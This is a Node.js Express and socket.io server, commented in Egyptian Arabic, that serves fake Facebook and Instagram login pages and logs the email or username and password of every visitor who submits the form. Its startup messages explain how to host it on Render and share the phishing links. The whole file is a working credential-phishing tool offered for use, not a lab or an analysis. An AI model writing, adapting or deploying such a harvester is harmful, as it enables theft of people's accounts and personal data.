const express = require('express');
const http = require('http');
const path = require('path');
const { Server } = require('socket.io');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

// تحديد المجلد اللي فيه ملفات الـ html والصور
app.use(express.static('public'));

// 1. مسار صفحة فيسبوك
app.get('/fb', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'facebook-login.html')); 
});

// 2. مسار صفحة انستجرام
app.get('/ig', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'instagram-login.html'));
});

// 3. المسار الافتراضي 
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'facebook-login.html'));
});

// استقبال البيانات
io.on('connection', (socket) => {
    console.log('✅ حد فتح صفحة تسجيل الدخول');

    // السيرفر بيستقبل البيانات سواء من فيسبوك أو انستجرام
    socket.on('login_attempt', (credentials) => {
        console.log('⚠️ محاولة تسجيل دخول جديدة!');
        
        // هيقرا اليوزرنيم (من انستجرام) أو الإيميل (من فيسبوك)
        const userOrEmail = credentials.username || credentials.email;
        
        console.log('👤 الحساب:', userOrEmail);
        console.log('🔑 الباسورد:', credentials.password);
        console.log('-------------------------');
    });
});

// تشغيل السيرفر على ريندر
const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 السيرفر شغال بنجاح على بورت ${PORT}`);
    console.log(`💡 لما ترفع على ريندر، استخدم الروابط دي:`);
    console.log(`- للفيسبوك: https://your-app-name.onrender.com/fb`);
    console.log(`- للانستجرام: https://your-app-name.onrender.com/ig`);
});